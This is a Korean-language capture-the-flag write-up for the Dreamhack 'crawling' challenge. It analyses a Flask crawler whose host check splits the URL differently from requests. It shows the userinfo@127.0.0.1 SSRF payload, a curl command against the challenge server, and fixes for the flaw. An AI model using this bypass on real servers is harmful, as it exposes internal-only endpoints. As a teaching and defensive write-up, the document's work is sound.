# crawling

https://dreamhack.io/wargame/challenges/274

## 문제 분석

이 문제는 사용자가 입력한 URL을 서버가 대신 요청하고 응답 본문을 화면에 출력하는 크롤링 서비스입니다. Flask 애플리케이션은 `3333`번 포트에서 동작하며, 플래그는 `/admin` 엔드포인트에서만 반환됩니다. `/admin`은 요청의 출발지 주소(`request.remote_addr`)가 `127.0.0.1`인 경우에만 플래그를 응답하므로, 외부에서 직접 호출할 수 없습니다.

제공된 서버 소스코드는 다음과 같습니다.

```python
#app.py
from re import split
import socket
import requests
import ipaddress
from urllib.parse import urlparse
from flask import Flask, request, render_template

app = Flask(__name__)
app.flag = '__FLAG__'

def lookup(url):
    try:
        return socket.gethostbyname(url)
    except:
        return False

def check_global(ip):
    try:
        return (ipaddress.ip_address(ip)).is_global
    except:
        return False

def check_get(url):
    ip = lookup(urlparse(url).netloc.split(':')[0])
    if ip == False or ip =='0.0.0.0':
        return "Not a valid URL."
    res=requests.get(url)
    if check_global(ip) == False:
        return "Can you access my admin page~?"
    for i in res.text.split('>'):
        if 'referer' in i:
            ref_host = urlparse(res.headers.get('refer')).netloc.split(':')[0]
            if ref_host == 'localhost':
                return False
            if ref_host == '127.0.0.1':
                return False 
    res=requests.get(url)
    return res.text

@app.route('/admin')
def admin_page():
    if request.remote_addr != '127.0.0.1':
        return "This is local page!"
    return app.flag

@app.route('/validation')
def validation():
    url = request.args.get('url', '')
    ip = lookup(urlparse(url).netloc.split(':')[0])
    res = check_get(url)
    return render_template('validation.html', url=url, ip=ip, res=res)

@app.route('/')
def index():
    return render_template('index.html')

if __name__=='__main__':
    app.run(host='0.0.0.0', port=3333)
```

`/validation`은 `url` 파라미터를 받아 `check_get()`에 전달합니다. `check_get()`은 다음 순서로 동작합니다.

1. `urlparse(url).netloc`에서 `:` 앞부분을 호스트로 간주하고 `socket.gethostbyname()`으로 IP를 조회합니다.
2. 조회에 실패하거나 `0.0.0.0`이면 `Not a valid URL.`을 반환합니다.
3. `requests.get(url)`로 URL을 요청합니다.
4. 1번에서 조회한 IP가 전역 주소(`is_global`)가 아니면 `Can you access my admin page~?`를 반환합니다.
5. 응답 본문에 `referer` 문자열이 있는지 검사하고, 통과하면 `requests.get(url)`을 한 번 더 호출하여 본문을 반환합니다.

---

## 취약점 분석

### 1. 검증 대상 호스트와 실제 요청 대상 호스트의 불일치

서버의 IP 검증은 `urlparse(url).netloc.split(':')[0]`로 추출한 문자열만을 대상으로 합니다. 반면 실제 요청은 원본 `url` 전체를 `requests.get()`에 전달합니다. 두 단계가 서로 다른 방식으로 URL을 해석하므로, 검증 대상과 요청 대상이 달라질 수 있습니다.

URL 표준(RFC 3986)에서 `netloc`은 다음 구조를 가집니다.

```text
[userinfo@]host[:port]
```

`@` 앞부분은 사용자 인증 정보(`userinfo`)이며, 실제 접속 대상은 `@` 뒤의 `host:port`입니다. 다음 URL을 기준으로 두 해석을 비교합니다.

```text
http://111.111.111.111:8080@127.0.0.1:3333/admin
```

| 구분 | 해석 방식 | 호스트 |
| --- | --- | --- |
| 서버 검증 | `netloc.split(':')[0]` | `111.111.111.111` |
| `requests` 실제 접속 | `userinfo@host:port` 규칙 | `127.0.0.1` (포트 `3333`) |

서버 검증은 `netloc` 값 `111.111.111.111:8080@127.0.0.1:3333`을 `:` 기준으로 분할하여 첫 번째 요소인 `111.111.111.111`을 호스트로 취급합니다. 이 주소는 전역 IP이므로 `check_global()`을 통과합니다. 그러나 `requests`는 `111.111.111.111:8080`을 `userinfo`(사용자명 `111.111.111.111`, 비밀번호 `8080`)로 해석하고, `127.0.0.1:3333`으로 접속합니다.

```mermaid
flowchart LR
    A["입력 URL"] --> B["check_get 검증<br/>host = 111.111.111.111"]
    A --> C["requests.get 실제 요청<br/>host = 127.0.0.1:3333"]
    B --> D["is_global 통과"]
    C --> E["/admin 접근<br/>remote_addr = 127.0.0.1"]
    D --> F["응답 본문 반환"]
    E --> F
```

### 2. 서버 자신을 향한 요청의 출발지 주소

`requests.get()`을 호출하는 주체는 Flask 서버 프로세스입니다. 서버가 `127.0.0.1:3333`으로 접속하면 `/admin` 핸들러가 확인하는 `request.remote_addr`는 `127.0.0.1`이 됩니다. 따라서 `request.remote_addr != '127.0.0.1'` 조건이 거짓이 되어 `app.flag`가 응답으로 반환됩니다. 이 구조가 SSRF(Server-Side Request Forgery)입니다.

### 3. 응답 본문 필터의 무효화

`check_get()`은 응답 본문을 `>` 기준으로 분할하여 `referer` 문자열이 포함된 조각이 있는지 검사합니다. `/admin`의 응답 본문은 플래그 문자열 하나뿐이며 `referer`를 포함하지 않으므로, 이 검사 블록은 실행되지 않습니다.

### 4. 검증 이전에 실행되는 요청

`check_get()`은 `check_global(ip)`를 판정하기 전에 `requests.get(url)`을 먼저 호출합니다. 즉 사설 IP나 루프백 주소를 입력해도 서버는 요청을 먼저 전송하고, 이후에 응답을 차단할 뿐입니다. 요청 자체가 서버 내부에서 실행되므로 부수 효과가 있는 내부 엔드포인트를 대상으로 하는 경우 차단 로직이 보호 효과를 갖지 못합니다. 이 문제에서는 `/admin`이 응답만 반환하므로 본문 노출 경로를 막는 것이 우회 대상이 됩니다.

---

## 익스플로잇

### 페이로드 구성

`userinfo` 영역에 전역 IP를 두고, `@` 뒤에 루프백 주소와 `/admin` 경로를 지정합니다.

```text
http://111.111.111.111:8080@127.0.0.1:3333/admin
```

각 구성 요소의 역할은 다음과 같습니다.

* `111.111.111.111:8080`: `check_get()`의 `split(':')[0]` 검증을 통과시키기 위한 `userinfo`입니다. 전역 IP이므로 `is_global`이 참이 됩니다.
* `127.0.0.1:3333`: `requests`가 실제로 접속하는 서버 자신의 주소입니다.
* `/admin`: 플래그를 반환하는 엔드포인트입니다.

### 실행

문제 서버의 `/validation`에 `url` 파라미터로 페이로드를 전달합니다.

```bash
# 서버 주소와 포트는 문제 인스턴스에 맞게 변경합니다.
# --data-urlencode 옵션으로 @, : 문자를 안전하게 인코딩합니다.
curl -G "http://host3.dreamhack.games:포트번호/validation" \
  --data-urlencode "url=http://111.111.111.111:8080@127.0.0.1:3333/admin"
```

서버 내부의 처리 흐름은 다음과 같습니다.

```python
# 로컬에서 동일한 해석 차이를 확인하는 코드
from urllib.parse import urlparse

url = "http://111.111.111.111:8080@127.0.0.1:3333/admin"
parsed = urlparse(url)

# 서버 검증이 사용하는 값
print(parsed.netloc.split(':')[0])   # 111.111.111.111

# 표준 파서가 해석하는 실제 접속 대상
print(parsed.hostname)               # 127.0.0.1
print(parsed.port)                   # 3333
print(parsed.username, parsed.password)  # 111.111.111.111 8080
```

`netloc.split(':')[0]`과 `hostname`이 서로 다른 값을 반환하는 점이 취약점의 핵심입니다. 서버는 전자로 검증하고 `requests`는 후자로 접속합니다. `check_get()`은 `111.111.111.111`의 검증을 통과한 뒤 `127.0.0.1:3333/admin`의 응답인 플래그를 `res.text`로 반환하며, `validation.html` 템플릿이 이를 화면에 출력합니다.

---

## 적용 시 고려해야 할 점

### 대응 방안

1. **파싱 결과의 일관된 사용**: 검증과 요청에 같은 파싱 결과를 사용해야 합니다. `urlparse(url).hostname`으로 호스트를 추출하고, `userinfo`가 포함된 URL은 거부하는 방식이 있습니다.

    ```python
    from urllib.parse import urlparse

    def parse_safe(url):
        p = urlparse(url)
        # http, https 외 스킴과 userinfo 포함 URL을 거부합니다.
        if p.scheme not in ('http', 'https') or p.username or p.password:
            return None
        return p.hostname
    ```

2. **DNS 조회 결과 고정**: 검증 시점에 조회한 IP로 직접 접속해야 합니다. 검증용 조회와 요청용 조회를 분리하면 DNS Rebinding으로 두 결과가 달라질 수 있습니다.
3. **요청 이전에 검증 수행**: `check_global()` 판정을 `requests.get()` 호출보다 먼저 수행해야 합니다.
4. **리다이렉트 제한**: `requests.get(url, allow_redirects=False)`로 설정하거나, 리다이렉트 목적지마다 동일한 검증을 반복해야 합니다.
5. **접근 제어 방식 변경**: `remote_addr` 기반 인증은 SSRF에 취약하므로, 내부 관리 기능에는 별도의 인증 토큰이나 네트워크 분리를 적용해야 합니다.


## 결론

이 문제는 URL 검증과 URL 요청이 서로 다른 해석 규칙을 사용할 때 발생하는 SSRF 취약점을 다룹니다. 서버는 `netloc.split(':')[0]`으로 검증한 호스트와 `requests`가 접속하는 호스트가 일치한다고 가정했으나, `userinfo@host` 구문으로 두 값을 분리할 수 있었습니다. 그 결과 외부 요청자가 서버 내부의 `127.0.0.1` 전용 엔드포인트에서 응답을 받아 플래그를 획득할 수 있었습니다.

검증과 요청에 동일한 파싱 결과를 사용하고, 검증을 요청보다 먼저 수행하며, `remote_addr`만으로 접근을 통제하지 않는 세 가지 원칙을 적용하면 같은 유형의 취약점을 방지할 수 있습니다.
